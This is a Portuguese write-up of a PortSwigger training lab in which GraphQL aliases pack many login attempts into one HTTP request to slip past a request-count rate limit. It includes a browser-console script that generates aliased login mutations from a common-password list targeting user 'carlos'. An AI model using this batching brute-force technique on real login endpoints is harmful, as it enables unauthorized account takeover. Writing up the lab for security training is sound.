# Lab 04 — Bypassing GraphQL Brute Force Protections

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/graphql/lab-graphql-brute-force-protections  
**Categoria:** GraphQL

## Objetivo
Usar aliases GraphQL para executar múltiplas tentativas de login em uma única requisição HTTP, bypassando proteções de rate limiting baseadas em contagem de requests.

## Vulnerabilidade
O servidor implementa rate limiting por requisição HTTP (bloqueia após 3 tentativas de login com senha errada). GraphQL permite aliases — múltiplas operações com o mesmo nome em uma única requisição, cada uma com um alias único. Como todas as tentativas são enviadas em uma única requisição HTTP, o rate limit (que conta requisições, não operações) não é ativado.

## Passos para resolver
1. Tente login com senha errada 3 vezes. A API retorna erro de bloqueio temporário.
2. Abra o console do navegador e execute o script gerador de aliases.
3. O resultado é uma mutation com 20+ aliases — copie para o clipboard.
4. Capture uma requisição de login no Burp, envie para o Repeater.
5. Substitua o body pelo payload de aliases gerado. Remova as variáveis e o campo `operationName`.
6. Envie a requisição. Procure na resposta qual alias retornou `"success": true`.
7. Use as credenciais descobertas para fazer login como carlos.

## Payload / Script

**Script gerador de aliases (cole no console do browser):**
```javascript
const SENHAS = ['123456', 'password', 'admin', '12345678', 'qwerty',
                'abc123', 'monkey', '1234567', 'letmein', 'dragon',
                '1234', '696969', 'shadow', 'master', '666666',
                'qwertyuiop', '123321', 'mustang', '1234567890', 'michael'];

let mutation = 'mutation {\n';
SENHAS.forEach((senha, i) => {
    mutation += `  bruteforce${i}:login(input:{password: "${senha}", username: "carlos"}) {
    token
    success
  }\n`;
});
mutation += '}';

copy(mutation);
console.log('Payload copiado para clipboard!');
```

**Resultado — mutation com aliases:**
```graphql
mutation {
  bruteforce0: login(input: { password: "123456", username: "carlos" }) {
    token
    success
  }
  bruteforce1: login(input: { password: "password", username: "carlos" }) {
    token
    success
  }
  bruteforce2: login(input: { password: "admin", username: "carlos" }) {
    token
    success
  }
  ...
}
```

## Por que funciona
GraphQL normalmente não permite múltiplas operações com o mesmo nome em uma requisição. Aliases resolvem isso prefixando cada operação com um identificador único (`bruteforce0:`, `bruteforce1:`, etc.). O servidor GraphQL executa cada aliased operation sequencialmente, testando cada senha. O rate limiting da aplicação verifica apenas o número de requisições HTTP recebidas — como todas as tentativas chegam em uma única requisição, o contador nunca atinge o limite de bloqueio. O servidor GraphQL executa as 20+ operações de login e retorna todas as respostas em um único JSON de resposta.
